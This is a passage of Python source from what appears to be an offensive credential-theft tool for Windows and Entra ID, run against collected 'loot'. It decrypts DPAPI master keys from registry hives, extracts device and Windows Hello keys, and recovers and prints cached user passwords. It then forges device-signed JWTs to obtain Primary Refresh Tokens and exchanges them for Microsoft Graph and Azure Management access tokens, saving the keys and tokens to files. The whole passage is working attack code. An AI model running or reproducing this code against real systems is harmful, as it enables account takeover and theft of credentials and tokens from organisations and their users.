                raw = ext.value.value
                if raw[0:1] == b'\x04':
                    guid_bytes = raw[2:] if raw[1] < 0x80 else raw[3:]
                else:
                    guid_bytes = raw
                if len(guid_bytes) >= 16:
                    guid = str(uuid.UUID(bytes_le=guid_bytes[:16]))
                    if guid in transport_keys:
                        return guid, cert, cert_der

    # Fallback: device cert (MS-Organization-Access, not P2P) with first transport key
    for cert, cert_der in certs:
        issuer_str = cert.issuer.rfc4514_string()
        if 'MS-Organization-Access' in issuer_str and 'P2P' not in issuer_str:
            first_key = list(transport_keys.keys())[0]
            return first_key, cert, cert_der

    return None, None, None


def extract_device_rsa_key(machine_crypto_dir, system_masterkeys_dir, system_hive, security_hive, certs_dir):
    """Extract device RSA private key from machine-scope CNG keys.
    Returns (rsa_key_pem_bytes, matched_cert, cert_der) or (None, None, None).
    """
    from cryptography import x509
    from cryptography.hazmat.backends import default_backend
    from cryptography.hazmat.primitives import serialization

    if not os.path.exists(machine_crypto_dir) or not os.listdir(machine_crypto_dir):
        return None, None, None

    # Load device cert to get the RSA modulus we need to match
    device_cert = None
    device_cert_der = None
    if os.path.exists(certs_dir):
        for cert_file in os.listdir(certs_dir):
            if not cert_file.endswith('.der'):
                continue
            with open(os.path.join(certs_dir, cert_file), 'rb') as f:
                der = f.read()
            try:
                cert = x509.load_der_x509_certificate(der, default_backend())
                issuer = cert.issuer.rfc4514_string()
                if 'MS-Organization-Access' in issuer and 'P2P' not in issuer:
                    device_cert = cert
                    device_cert_der = der
                    break
            except:
                continue

    if device_cert is None:
        return None, None, None

    target_modulus = device_cert.public_key().public_numbers().n

    # Decrypt system-scope master keys
    print('[*] Decrypting system-scope master keys for device key...')
    sys_master_keys = {}
    if os.path.exists(system_masterkeys_dir):
        reg = dpapick3_registry.Regedit()
        secrets = reg.get_lsa_secrets(security_hive, system_hive)
        dpapi_system = secrets.get('DPAPI_SYSTEM', {}).get('CurrVal')
        if dpapi_system:
            mkp = dpapick3_masterkey.MasterKeyPool()
            mkp.loadDirectory(system_masterkeys_dir)
            mkp.addSystemCredential(dpapi_system)
            mkp.try_credential_hash(None, None)
            for guid in os.listdir(system_masterkeys_dir):
                if guid.startswith('.') or guid == 'Preferred':
                    continue
                try:
                    mks = mkp.getMasterKeys(guid.encode())
                    for mk in mks:
                        if mk.decrypted:
                            sys_master_keys[guid] = mk.get_key()
                except:
                    pass

    if not sys_master_keys:
        print('[!] No system-scope master keys decrypted')
        return None, None, None

    # Scan machine CNG keys for matching RSA key
    for filename in os.listdir(machine_crypto_dir):
        filepath = os.path.join(machine_crypto_dir, filename)
        if not os.path.isfile(filepath):
            continue
        try:
            cng_key = CNGKeyFile(filepath)
        except:
            continue

        pub = cng_key.public_key_field
        rsa1_pos = pub.find(b'RSA1')
        if rsa1_pos < 0:
            continue

        blob = pub[rsa1_pos:]
        pub_exp_len = int.from_bytes(blob[8:12], 'little')
        mod_len = int.from_bytes(blob[12:16], 'little')
        offset = 24 + pub_exp_len
        n = int.from_bytes(blob[offset:offset+mod_len], 'big')

        if n != target_modulus:
            continue

        print(f'[+] Found device RSA key file: {filename}')

        pk_blob = dpapick3_blob.DPAPIBlob(cng_key.private_key_blob)
        mk_guid = pk_blob.mkguid.encode() if isinstance(pk_blob.mkguid, str) else pk_blob.mkguid
        matched_mk = None
        for mk_id, mk_data in sys_master_keys.items():
            if mk_id.lower() in mk_guid.decode().lower():
                matched_mk = mk_data
                break

        if matched_mk is None:
            print(f'[-] No matching system-scope master key for {mk_guid}')
            continue

        pk_blob.decrypt(matched_mk, entropy=ENTROPY_PRIVATE_KEY)
        if pk_blob.decrypted:
            data = pk_blob.cleartext
            if data[:4] == b'RSA2':
                device_rsa = parse_rsa2_blob(data)
                pem_bytes = device_rsa.export_key('PEM')
                print(f'[+] Device RSA key decrypted')
                return pem_bytes, device_cert, device_cert_der

    print('[!] Device RSA key not found in machine CNG keys')
    return None, None, None


def compute_ngc_kid(rsa_key):
    """Compute the NGC key ID (kid) as base64(sha256(BCRYPT_RSAKEY_BLOB))."""
    import base64
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.serialization import load_pem_private_key
    from cryptography.hazmat.backends import default_backend

    if isinstance(rsa_key, bytes):
        key = load_pem_private_key(rsa_key, password=None, backend=default_backend())
    else:
        key = load_pem_private_key(rsa_key.export_key('PEM'), password=None, backend=default_backend())

    pn = key.public_key().public_numbers()
    e_bytes = pn.e.to_bytes((pn.e.bit_length() + 7) // 8, byteorder='big')
    n_bytes = pn.n.to_bytes((pn.n.bit_length() + 7) // 8, byteorder='big')

    cng_blob = (
        b'RSA1'
        + struct.pack('<L', key.key_size)
        + struct.pack('<L', len(e_bytes))
        + struct.pack('<L', len(n_bytes))
        + struct.pack('<L', 0)
        + struct.pack('<L', 0)
        + e_bytes + n_bytes
    )

    digest = hashes.Hash(hashes.SHA256())
    digest.update(cng_blob)
    return base64.b64encode(digest.finalize()).decode('utf-8')


def parse_encrypted_password_blob(data):
    """Parse the EncData/IV/EncPassword structure from NGC vault or registry."""
    enc_data_len = int(reverse_bytes(data[4:8]).hex(), 16)
    iv_len = int(reverse_bytes(data[8:12]).hex(), 16)
    enc_pwd_len = int(reverse_bytes(data[12:16]).hex(), 16)
    offset = 20
    enc_data = data[offset:offset + enc_data_len]
    offset += enc_data_len
    iv = data[offset:offset + iv_len]
    offset += iv_len
    enc_pwd = data[offset:offset + enc_pwd_len]
    return enc_data, iv, enc_pwd


def decrypt_vault_policy(vault_dir, master_keys_dir, system_hive, security_hive):
    """Decrypt the vault Policy.vpol to get AES decryption keys."""
    from Crypto.Cipher import AES as AES_Cipher

    vpol_path = os.path.join(vault_dir, 'Policy.vpol')
    if not os.path.exists(vpol_path):
        return None, None

    mkp = dpapick3_masterkey.MasterKeyPool()
    mkp.loadDirectory(master_keys_dir)
    reg = dpapick3_registry.Regedit()
    secrets = reg.get_lsa_secrets(security_hive, system_hive)
    dpapi_system = secrets.get('DPAPI_SYSTEM', {}).get('CurrVal')
    if not dpapi_system:
        return None, None
    mkp.addSystemCredential(dpapi_system)
    mkp.try_credential_hash(None, None)

    with open(vpol_path, 'rb') as f:
        vpol_data = f.read()

    descr_len = int(reverse_bytes(vpol_data[20:24]).hex(), 16)
    offset = 24 + descr_len + 12
    remainder = vpol_data[offset:]
    vpol_blob = None
    while len(remainder) >= 4:
        store_len = int(reverse_bytes(remainder[:4]).hex(), 16)
        remainder = remainder[4:]
        if store_len == 0:
            break
        blob_len = int(reverse_bytes(remainder[32:36]).hex(), 16)
        vpol_blob = dpapick3_blob.DPAPIBlob(remainder[36:36+blob_len])
        remainder = remainder[36+store_len:]

    if vpol_blob is None:
        return None, None

    mks = mkp.getMasterKeys(vpol_blob.mkguid.encode())
    for mk in (mks or []):
        if mk.decrypted:
            vpol_blob.decrypt(mk.get_key())
            if vpol_blob.decrypted:
                break

    if not vpol_blob.decrypted:
        print('[-] Failed to decrypt Policy.vpol')
        return None, None

    cleartext = vpol_blob.cleartext
    keys = []
    offset = 0
    while len(cleartext[offset:]) >= 4:
        entry_len = int(reverse_bytes(cleartext[offset:offset+4]).hex(), 16)
        if entry_len == 0:
            break
        data_len = int(reverse_bytes(cleartext[offset+20:offset+24]).hex(), 16)
        key_data = cleartext[offset+24:offset+24+data_len]
        keys.append(key_data)
        offset += 4 + entry_len
    if len(keys) < 2:
        return None, None
    return keys[0], keys[1]


def parse_vcrd_for_ngc(vault_dir, aes256_key):
    """Parse VCRD files in vault to find NGC credential and extract EncData/IV/EncPassword."""
    from Crypto.Cipher import AES as AES_Cipher

    for fname in os.listdir(vault_dir):
        if not fname.lower().endswith('.vcrd'):
            continue
        with open(os.path.join(vault_dir, fname), 'rb') as f:
            data = f.read()

        descr_len = int(reverse_bytes(data[36:40]).hex(), 16)
        remainder = data[40+descr_len:]

        attr_hdr_len = int(reverse_bytes(remainder[:4]).hex(), 16)
        remainder = remainder[4+attr_hdr_len:]

        b_iv = b''
        b_data = b''
        while len(remainder) >= 16:
            remainder = remainder[16:]
            if len(remainder) < 5:
                break
            if remainder[4] == 0:
                remainder = remainder[6:]
                data_len = int(reverse_bytes(remainder[:4]).hex(), 16)
                remainder = remainder[4:]
                has_iv = remainder[0]
                if has_iv == 1:
                    iv_len = int(reverse_bytes(remainder[1:5]).hex(), 16)
                    b_iv = remainder[5:5+iv_len]
                    b_data = remainder[5+iv_len:data_len]
                else:
                    remainder = remainder[1:data_len]
                break
            else:
                size = int(reverse_bytes(remainder[:4]).hex(), 16)
                remainder = remainder[4:]

        if not b_data or not aes256_key:
            continue

        cipher = AES_Cipher.new(aes256_key, AES_Cipher.MODE_CBC, iv=b_iv)
        decrypted = cipher.decrypt(b_data)

        num_containers = int(reverse_bytes(decrypted[4:8]).hex(), 16)
        containers = {}
        ctr_offset = 12
        for _ in range(num_containers):
            cid = int(reverse_bytes(decrypted[ctr_offset:ctr_offset+4]).hex(), 16)
            csize = int(reverse_bytes(decrypted[ctr_offset+4:ctr_offset+8]).hex(), 16)
            containers[cid] = decrypted[ctr_offset+8:ctr_offset+8+csize]
            ctr_offset += 8 + csize

        if 1 in containers and containers[1].decode(errors='ignore').startswith('N\x00G\x00C\x00'):
            if 3 in containers:
                return parse_encrypted_password_blob(containers[3])

    return None, None, None


def recover_cached_password(vault_rsa_key, loot_dir, master_keys_dir, system_hive, security_hive, user_sid=None):
    """Recover cached Entra password using the vault RSA key.

    Tries registry-based approach first (NgcPin/Credentials), then falls back to vault VCRD.
    """
    from Crypto.Cipher import AES as AES_Cipher

    enc_data = iv = enc_pwd = None

    # Approach 1: Registry-based (NgcPin directory with SID.bin files)
    ngcpin_dir = os.path.join(loot_dir, 'NgcPin')
    if os.path.exists(ngcpin_dir):
        for fname in os.listdir(ngcpin_dir):
            if fname.endswith('.bin'):
                sid = fname.replace('.bin', '')
                if user_sid and sid != user_sid:
                    continue
                with open(os.path.join(ngcpin_dir, fname), 'rb') as f:
                    blob = f.read()
                if len(blob) > 20:
                    enc_data, iv, enc_pwd = parse_encrypted_password_blob(blob)
                    print(f'[+] Encrypted password loaded from registry (SID: {sid})')
                    break

    # Approach 2: Vault-based (Policy.vpol + VCRD)
    if enc_data is None:
        vault_dir = os.path.join(loot_dir, 'Vault')
        if os.path.exists(vault_dir) and os.path.exists(os.path.join(vault_dir, 'Policy.vpol')):
            print('[*] Trying vault-based password recovery...')
            aes128, aes256 = decrypt_vault_policy(vault_dir, master_keys_dir, system_hive, security_hive)
            if aes256:
                enc_data, iv, enc_pwd = parse_vcrd_for_ngc(vault_dir, aes256)
                if enc_data is not None:
                    print('[+] Encrypted password loaded from vault VCRD')

    if enc_data is None:
        print('[-] No encrypted password data found')
        return None

    print(f'[+] EncData:     {enc_data.hex()[:60]}...')
    print(f'[+] IV:          {iv.hex()}')
    print(f'[+] EncPassword: {enc_pwd.hex()[:60]}...')

    # RSA decrypt EncData → AES key
    cipher = PKCS1_v1_5.new(vault_rsa_key)
    try:
        aes_key = cipher.decrypt(enc_data, b'')
    except Exception as e:
        print(f'[-] RSA decryption of EncData failed: {e}')
        return None

    if not aes_key or len(aes_key) == 0:
        print('[-] RSA decryption produced empty result')
        return None

    print(f'[+] AES key:     {aes_key.hex()}')

    # AES-CBC decrypt EncPassword → plaintext
    try:
        aes_cipher = AES_Cipher.new(aes_key, AES_Cipher.MODE_CBC, iv)
        plaintext = aes_cipher.decrypt(enc_pwd)
        password = plaintext.decode('UTF-16LE').split('\x00')[0]
        print(f'[+] Recovered password: {password}')
        return password
    except Exception as e:
        print(f'[-] AES decryption failed: {e}')
        return None


def attempt_password_prt(username, password, device_rsa_pem, device_cert, device_cert_der,
                         transport_keys, certs_dir, loot_dir):
    """Request a PRT using recovered password + device cert (ROPC-style device auth)."""
    import requests
    import json
    import base64
    from cryptography.hazmat.primitives import serialization
    import jwt

    if not device_rsa_pem or not device_cert_der:
        print('[-] Cannot attempt password PRT without device RSA key + cert')
        print(f'[+] roadtx command:')
        print(f'    roadtx auth -u {username} -p \'{password}\'')
        return False

    # Get nonce
    resp = requests.post('https://login.microsoftonline.com/common/oauth2/token',
                         data={'grant_type': 'srv_challenge'})
    if resp.status_code != 200:
        print(f'[-] Nonce request failed: {resp.status_code}')
        return False
    nonce = resp.json().get('Nonce')

    # Build device-signed JWT with password grant
    now = int(time.time())
    x5c_value = base64.b64encode(device_cert_der).decode()

    outer_jwt = jwt.encode(
        {'client_id': '29d9ed98-a469-4536-ade2-f981bc1d605e',
         'request_nonce': nonce, 'scope': 'openid aza ugs',
         'win_ver': '10.0.19041.868',
         'grant_type': 'password',
         'username': username, 'password': password},
        device_rsa_pem, algorithm='RS256',
        headers={'x5c': x5c_value, 'kdf_ver': 2}
    )

    resp = requests.post(
        'https://login.microsoftonline.com/common/oauth2/token',
        data={'windows_api_version': '2.2',
              'grant_type': 'urn:ietf:params:oauth:grant-type:jwt-bearer',
              'request': outer_jwt, 'client_info': '1', 'tgt': True}
    )

    if resp.status_code == 200:
        prt_data = resp.json()
        if 'refresh_token' in prt_data:
            print(f'[+] PRT OBTAINED via password auth!')
            print(f'[+] PRT: {prt_data["refresh_token"][:60]}...')

            prt_path = os.path.join(loot_dir, 'prt_data.json')
            with open(prt_path, 'w') as f:
                json.dump(prt_data, f, indent=2)
            print(f'[+] PRT data saved to {prt_path}')
            return True

    error_data = resp.json() if 'json' in resp.headers.get('content-type', '') else {}
    error_desc = error_data.get('error_description', resp.text[:400])
    print(f'[-] Password PRT failed: {error_data.get("error", resp.status_code)}')
    print(f'[-] {error_desc[:200]}')

    # Still export roadtx commands
    print(f'\n[+] Alternative auth commands:')
    print(f'    roadtx auth -u {username} -p \'{password}\'')
    print(f'    roadtx prt -c {loot_dir}/device.pem -k {loot_dir}/device_rsa.pem '
          f'-tk {loot_dir}/transport.pem -u {username} -p \'{password}\'')
    return False


def _create_stk_jwk(rsa_key):
    """Create a JWK public key representation for the session transport key."""
    import base64
    import json as _json
    pn = rsa_key.public_key().public_numbers()
    e_bytes = pn.e.to_bytes((pn.e.bit_length() + 7) // 8, byteorder='big')
    n_bytes = pn.n.to_bytes((pn.n.bit_length() + 7) // 8, byteorder='big')
    jwk = {
        'kty': 'RSA',
        'e': base64.urlsafe_b64encode(e_bytes).decode('utf-8'),
        'n': base64.urlsafe_b64encode(n_bytes).decode('utf-8'),
    }
    return _json.dumps(jwk, separators=(',', ':'))


def _decrypt_session_key_jwe(jwetoken, rsa_private_key):
    """Decrypt session key JWE using RSA-OAEP."""
    import base64
    from cryptography.hazmat.primitives.asymmetric import padding as apadding
    from cryptography.hazmat.primitives import hashes

    def _get_data(s):
        pad = 4 - len(s) % 4 if len(s) % 4 else 0
        return base64.urlsafe_b64decode(s + '=' * pad)

    parts = jwetoken.split('.')
    wrapped_key = _get_data(parts[1])
    return rsa_private_key.decrypt(
        wrapped_key,
        apadding.OAEP(apadding.MGF1(hashes.SHA1()), hashes.SHA1(), None)
    )


def _decrypt_session_key_jwe_ecdh(jwetoken, ec_private_key):
    """Decrypt session key JWE using ECDH-ES (for ECDSA transport keys)."""
    import base64, json, struct
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.kdf.concatkdf import ConcatKDFHash
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM

    def _get_data(s):
        pad = 4 - len(s) % 4 if len(s) % 4 else 0
        return base64.urlsafe_b64decode(s + '=' * pad)

    parts = jwetoken.split('.')
    header = json.loads(_get_data(parts[0]))
    iv = _get_data(parts[2])
    ciphertext = _get_data(parts[3])
    tag = _get_data(parts[4])

    epk = header.get('epk', {})
    pub_numbers = ec.EllipticCurvePublicNumbers(
        curve=ec.SECP256R1(),
        x=int.from_bytes(_get_data(epk['x']), byteorder='big'),
        y=int.from_bytes(_get_data(epk['y']), byteorder='big'),
    )
    peer_pubkey = pub_numbers.public_key()
    shared_key = ec_private_key.exchange(ec.ECDH(), peer_pubkey)

    alg = header.get('enc', 'A256GCM')
    apu = _get_data(header.get('apu', ''))
    apv = _get_data(header.get('apv', ''))

    otherinfo = struct.pack('>I', len(alg)) + alg.encode()
    otherinfo += struct.pack('>I', len(apu)) + apu
    otherinfo += struct.pack('>I', len(apv)) + apv
    otherinfo += struct.pack('>I', 256)

    ckdf = ConcatKDFHash(algorithm=hashes.SHA256(), length=32, otherinfo=otherinfo)
    derived_key = ckdf.derive(shared_key)

    aesgcm = AESGCM(derived_key)
    aad = parts[0].encode('ascii')
    plaintext = aesgcm.decrypt(iv, ciphertext + tag, aad)
    return plaintext


def _decrypt_session_key_jwe_auto(jwetoken, stk_private, device_rsa_pem, transport_keys):
    """Try all available keys to decrypt the session key JWE."""
    import json, base64
    from cryptography.hazmat.primitives import serialization

    def _get_data(s):
        pad = 4 - len(s) % 4 if len(s) % 4 else 0
        return base64.urlsafe_b64decode(s + '=' * pad)

    parts = jwetoken.split('.')
    header = json.loads(_get_data(parts[0]))
    alg = header.get('alg', '')
    print(f'[*] Session key JWE algorithm: {alg}')

    if 'ECDH' in alg and transport_keys:
        for tk_id, tk_key in transport_keys.items():
            try:
                session_key = _decrypt_session_key_jwe_ecdh(jwetoken, tk_key)
                print(f'[+] Session key decrypted with transport key {tk_id}: {session_key.hex()[:32]}...')
                return session_key
            except Exception:
                continue

    if 'RSA' in alg:
        if stk_private:
            try:
                session_key = _decrypt_session_key_jwe(jwetoken, stk_private)
                print(f'[+] Session key decrypted with STK: {session_key.hex()[:32]}...')
                return session_key
            except Exception:
                pass
        if device_rsa_pem:
            try:
                dev_key = serialization.load_pem_private_key(device_rsa_pem, password=None)
                session_key = _decrypt_session_key_jwe(jwetoken, dev_key)
                print(f'[+] Session key decrypted with device RSA key: {session_key.hex()[:32]}...')
                return session_key
            except Exception:
                pass

    if transport_keys:
        for tk_id, tk_key in transport_keys.items():
            try:
                session_key = _decrypt_session_key_jwe_ecdh(jwetoken, tk_key)
                print(f'[+] Session key decrypted with transport key {tk_id}: {session_key.hex()[:32]}...')
                return session_key
            except Exception:
                continue

    print(f'[!] Session key decryption failed (tried all available keys)')
    return None


def _calculate_derived_key(session_key, context):
    """Calculate KBKDF-HMAC derived key for PRT session key operations."""
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.kdf.kbkdf import CounterLocation, KBKDFHMAC, Mode
    from cryptography.hazmat.backends import default_backend
    kdf = KBKDFHMAC(
        algorithm=hashes.SHA256(),
        mode=Mode.CounterMode,
        length=32, rlen=4, llen=4,
        location=CounterLocation.BeforeFixed,
        label=b"AzureAD-SecureConversation",
        context=context, fixed=None,
        backend=default_backend()
    )
    return kdf.derive(session_key)


def _calculate_derived_key_v2(session_key, context, jwt_body):
    """KDF v2: SHA256(context + jwt_body) as KBKDF context."""
    from cryptography.hazmat.primitives import hashes
    digest = hashes.Hash(hashes.SHA256())
    digest.update(context)
    digest.update(jwt_body)
    kdf_context = digest.finalize()
    return _calculate_derived_key(session_key, kdf_context)


def exchange_prt_for_tokens(prt, session_key, resource='https://graph.microsoft.com/.default',
                            client_id='1b730954-1685-4b74-9bfd-dac224a7b894'):
    """Exchange a PRT + session key for access/refresh tokens using session key-signed JWT."""
    import jwt
    import requests
    import json
    import base64

    nonce_resp = requests.post('https://login.microsoftonline.com/common/oauth2/token',
                               data={'grant_type': 'srv_challenge'})
    if nonce_resp.status_code != 200:
        print(f'[-] Nonce request failed: {nonce_resp.status_code}')
        return None
    nonce = nonce_resp.json().get('Nonce')

    context = os.urandom(24)
    payload = {
        'refresh_token': prt,
        'is_primary': 'true',
        'request_nonce': nonce,
        'scope': f'openid {resource}',
        'client_id': client_id,
        'grant_type': 'refresh_token',
    }
    headers = {
        'ctx': base64.b64encode(context).decode('utf-8'),
        'kdf_ver': 2
    }

    temp_jwt = jwt.encode(payload, os.urandom(32), algorithm='HS256', headers=headers)
    jwt_body_b64 = temp_jwt.split('.')[1]
    jwt_body = base64.urlsafe_b64decode(jwt_body_b64 + '=' * (len(jwt_body_b64) % 4))

    derived_key = _calculate_derived_key_v2(session_key, context, jwt_body)
    signed_jwt = jwt.encode(payload, derived_key, algorithm='HS256', headers=headers)

    resp = requests.post(
        'https://login.microsoftonline.com/common/oauth2/token',
        data={
            'windows_api_version': '2.2',
            'grant_type': 'urn:ietf:params:oauth:grant-type:jwt-bearer',
            'request': signed_jwt,
            'client_info': '1'
        }
    )

    if resp.status_code == 200:
        return resp.json()

    error_data = resp.json() if 'json' in resp.headers.get('content-type', '') else {}

    if 'error' in error_data:
        err_text = error_data.get('error_description', '')
        if err_text.startswith('{') or err_text.startswith('eyJ'):
            try:
                decrypted = _decrypt_auth_response(err_text, session_key)
                return decrypted
            except Exception:
                pass

    print(f'[-] Token exchange failed: {error_data.get("error", resp.status_code)}')
    print(f'[-] {error_data.get("error_description", resp.text[:300])[:200]}')
    return None


def _decrypt_auth_response(response_data, session_key):
    """Decrypt an encrypted auth response JWE using the session key."""
    import base64, json
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM

    def _get_data(s):
        pad = 4 - len(s) % 4 if len(s) % 4 else 0
        return base64.urlsafe_b64decode(s + '=' * pad)

    header_data, _, iv, ciphertext, authtag = response_data.split('.')
    headers = json.loads(_get_data(header_data))
    ctx = base64.b64decode(headers['ctx'])
    derived_key = _calculate_derived_key(session_key, ctx)

    if len(_get_data(iv)) == 12:
        aesgcm = AESGCM(derived_key)
        plaintext = aesgcm.decrypt(_get_data(iv), _get_data(ciphertext) + _get_data(authtag),
                                   header_data.encode('utf-8'))
    else:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives import padding
        cipher = Cipher(algorithms.AES(derived_key), modes.CBC(_get_data(iv)))
        decryptor = cipher.decryptor()
        decrypted = decryptor.update(_get_data(ciphertext)) + decryptor.finalize()
        unpadder = padding.PKCS7(128).unpadder()
        plaintext = unpadder.update(decrypted) + unpadder.finalize()

    return json.loads(plaintext)


def attempt_entra_auth(whfb_key, username, transport_keys=None, certs_dir=None,
                       device_rsa_pem=None, device_cert=None, device_cert_der=None):
    """Full Entra ID PRT request with session key decryption and token exchange."""
    import jwt
    import requests
    import json
    import base64
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import rsa

    print('\n[*] Attempting Entra ID authentication...')

    if device_rsa_pem is None:
        print('[-] No device RSA key — cannot sign outer JWT')
        return False

    # Generate session transport key (STK) so we can decrypt the session key JWE
    stk_private = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    stk_jwk = _create_stk_jwk(stk_private)

    # Step 1: Get nonce
    resp = requests.post('https://login.microsoftonline.com/common/oauth2/token',
                         data={'grant_type': 'srv_challenge'})
    if resp.status_code != 200:
        print(f'[-] Nonce request failed: {resp.status_code}')
        return False
    nonce = resp.json().get('Nonce')
    print(f'[+] Got nonce: {nonce[:40]}...')

    # Step 2 + 3: Build and send PRT request
    now = int(time.time())
    whfb_pem = whfb_key.export_key('PEM')
    kid = compute_ngc_kid(whfb_key)
    x5c_value = base64.b64encode(device_cert_der).decode() if device_cert_der else None

    # v3: scope "openid aza offline_access"
    inner_jwt_v3 = jwt.encode(
        {'iss': username, 'aud': 'common', 'iat': now - 3600, 'exp': now + 3600,
         'request_nonce': nonce, 'scope': 'openid aza offline_access'},
        whfb_pem, algorithm='RS256',
        headers={'kid': kid, 'use': 'ngc'}
    )
    print(f'[+] Inner JWT signed (RS256, kid={kid[:20]}...)')

    outer_payload_v3 = {
        'client_id': '38aa3b87-a06d-4817-b275-7a316988d93b',
        'request_nonce': nonce, 'scope': 'openid aza offline_access',
        'win_ver': '10.0.19041.868',
        'grant_type': 'urn:ietf:params:oauth:grant-type:jwt-bearer',
        'username': username, 'assertion': inner_jwt_v3,
    }
    outer_jwt_v3 = jwt.encode(outer_payload_v3, device_rsa_pem, algorithm='RS256',
                               headers={'x5c': x5c_value})

    print('[*] Requesting PRT (v3)...')
    prt_resp = requests.post(
        'https://login.microsoftonline.com/common/oauth2/v2.0/token',
        data={'prt_protocol_version': '3.0',
              'grant_type': 'urn:ietf:params:oauth:grant-type:jwt-bearer',
              'request': outer_jwt_v3, 'client_info': '1'}
    )

    if prt_resp.status_code != 200:
        print(f'[!] PRT v3 failed ({prt_resp.status_code}), falling back to v1...')
        inner_jwt_v1 = jwt.encode(
            {'iss': username, 'aud': 'common', 'iat': now - 3600, 'exp': now + 3600,
             'request_nonce': nonce, 'scope': 'openid aza ugs'},
            whfb_pem, algorithm='RS256',
            headers={'kid': kid, 'use': 'ngc'}
        )
        outer_payload_v1 = {
            'client_id': '38aa3b87-a06d-4817-b275-7a316988d93b',
            'request_nonce': nonce, 'scope': 'openid aza ugs',
            'win_ver': '10.0.19041.868',
            'grant_type': 'urn:ietf:params:oauth:grant-type:jwt-bearer',
            'username': username, 'assertion': inner_jwt_v1,
        }
        outer_jwt_v1 = jwt.encode(outer_payload_v1, device_rsa_pem, algorithm='RS256',
                                   headers={'x5c': x5c_value, 'kdf_ver': 2})
        prt_resp = requests.post(
            'https://login.microsoftonline.com/common/oauth2/token',
            data={'windows_api_version': '2.2',
                  'grant_type': 'urn:ietf:params:oauth:grant-type:jwt-bearer',
                  'request': outer_jwt_v1, 'client_info': '1', 'tgt': True}
        )

    loot_dir = os.path.dirname(certs_dir) if certs_dir else '.'

    if prt_resp.status_code == 200:
        prt_data = prt_resp.json()
        print(f'[+] PRT OBTAINED!')
        if 'refresh_token' in prt_data:
            print(f'[+] PRT: {prt_data["refresh_token"][:60]}...')

        # Step 5: Decrypt session key JWE
        session_key = None
        if 'session_key_jwe' in prt_data:
            session_key = _decrypt_session_key_jwe_auto(
                prt_data['session_key_jwe'], stk_private, device_rsa_pem, transport_keys)
            if session_key:
                prt_data['session_key'] = session_key.hex()

        prt_path = os.path.join(loot_dir, 'prt_data.json')
        with open(prt_path, 'w') as f:
            json.dump(prt_data, f, indent=2)
        print(f'[+] PRT data saved to {prt_path}')

        # Step 6: Exchange PRT for access tokens
        if session_key:
            print('\n[*] Exchanging PRT for access tokens...')
            for resource_name, resource, cid in [
                ('MS Graph', 'https://graph.microsoft.com/.default', '1b730954-1685-4b74-9bfd-dac224a7b894'),
                ('Azure Management', 'https://management.azure.com/.default', '1b730954-1685-4b74-9bfd-dac224a7b894'),
            ]:
                print(f'[*]   {resource_name}...')
                tokens = exchange_prt_for_tokens(prt_data['refresh_token'], session_key,
                                                 resource=resource, client_id=cid)
                if tokens and 'access_token' in tokens:
                    print(f'[+]   {resource_name} access token obtained!')
                    token_path = os.path.join(loot_dir, f'token_{resource_name.lower().replace(" ", "_")}.json')
                    with open(token_path, 'w') as f:
                        json.dump(tokens, f, indent=2)
                    print(f'[+]   Saved to {token_path}')
                elif tokens:
                    print(f'[!]   {resource_name}: got response but no access_token')
                    err_path = os.path.join(loot_dir, f'token_{resource_name.lower().replace(" ", "_")}_err.json')
                    with open(err_path, 'w') as f:
                        json.dump(tokens, f, indent=2)
        else:
            print('\n[*] Session key not available — use roadtx for token exchange:')
            print(f'    roadtx prt -c {loot_dir}/device.pem -k {loot_dir}/device_rsa.pem \\')
            print(f'        -hk {loot_dir}/auth_key.pem -u {username}')
            print(f'    roadtx prtauth -c {loot_dir}/device.pem -k {loot_dir}/device_rsa.pem')

        # Export all keys for roadtx compatibility
        _export_roadtx_keys(loot_dir, whfb_pem, device_rsa_pem, device_cert,
                            device_cert_der, transport_keys, certs_dir)

        return True

    error_data = prt_resp.json() if 'json' in prt_resp.headers.get('content-type', '') else {}
    error_desc = error_data.get('error_description', prt_resp.text[:400])
    print(f'[-] PRT request failed: {error_data.get("error", prt_resp.status_code)}')
    print(f'[-] {error_desc[:200]}')

    if '130004' in error_desc:
        print('\n[!] NGC key is NOT registered with Entra ID.')
        print('[!] The WHfB enrollment may not have completed cloud registration.')
        print('[!] On the target, sign in with WHfB PIN once with internet connectivity,')
        print('[!] or re-run: dsregcmd /forcerecovery')

    _export_roadtx_keys(loot_dir, whfb_pem, device_rsa_pem, device_cert,
                        device_cert_der, transport_keys, certs_dir)
    print(f'\n[+] roadtx command:')
    print(f'    roadtx prt -c {loot_dir}/device.pem -k {loot_dir}/device_rsa.pem '
          f'-hk {loot_dir}/whfb_key.pem -u {username}')
    return False


def _export_roadtx_keys(loot_dir, whfb_pem, device_rsa_pem, device_cert,
                        device_cert_der, transport_keys, certs_dir):
    """Export all keys in roadtx-compatible format."""
    from cryptography.hazmat.primitives import serialization

    if device_rsa_pem:
        with open(os.path.join(loot_dir, 'device_rsa.pem'), 'wb') as f:
            f.write(device_rsa_pem if isinstance(device_rsa_pem, bytes) else device_rsa_pem.encode())

    if transport_keys:
        matched_kid, _, _ = find_device_cert_for_keys(certs_dir, transport_keys) if certs_dir else (None, None, None)
        tk_id = matched_kid or list(transport_keys.keys())[0]
        tk = transport_keys[tk_id]
        with open(os.path.join(loot_dir, 'transport.pem'), 'wb') as f:
            f.write(tk.private_bytes(encoding=serialization.Encoding.PEM,
                                     format=serialization.PrivateFormat.PKCS8,
                                     encryption_algorithm=serialization.NoEncryption()))

    if device_cert_der and device_cert:
        with open(os.path.join(loot_dir, 'device.pem'), 'wb') as f:
            f.write(device_cert.public_bytes(serialization.Encoding.PEM))

    if whfb_pem:
        with open(os.path.join(loot_dir, 'whfb_key.pem'), 'wb') as f:
            f.write(whfb_pem if isinstance(whfb_pem, bytes) else whfb_pem.encode())


def run_offline(args):
    """Run in offline mode against already-collected artifacts."""
    print('[*] Running in offline mode...')
    loot_dir = args.loot_dir

    ngc_dir = os.path.join(loot_dir, 'Ngc')
    crypto_dir = os.path.join(loot_dir, 'CryptoKeys')
    mk_dir = os.path.join(loot_dir, 'MasterKeys')
